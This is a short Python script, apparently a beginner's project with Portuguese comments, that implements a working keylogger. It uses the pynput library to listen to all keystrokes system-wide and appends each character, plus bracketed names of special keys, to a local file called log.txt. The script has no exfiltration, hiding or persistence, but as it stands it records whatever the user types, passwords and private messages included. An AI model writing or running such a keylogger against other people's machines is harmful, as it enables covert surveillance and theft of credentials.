from pynput import keyboard

ignorar = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try: 
        #sendo tecla normal
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(f" ")
            elif key == keyboard.Key.enter:
                f.write(f"\n")
            elif key == keyboard.Key.tab:
                f.write(f"\t")
            elif key == keyboard.Key.backspace:
                f.write(f" ")    
            elif key == keyboard.Key.esc:
                f.write(f"[ESC]")
            elif key in ignorar:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()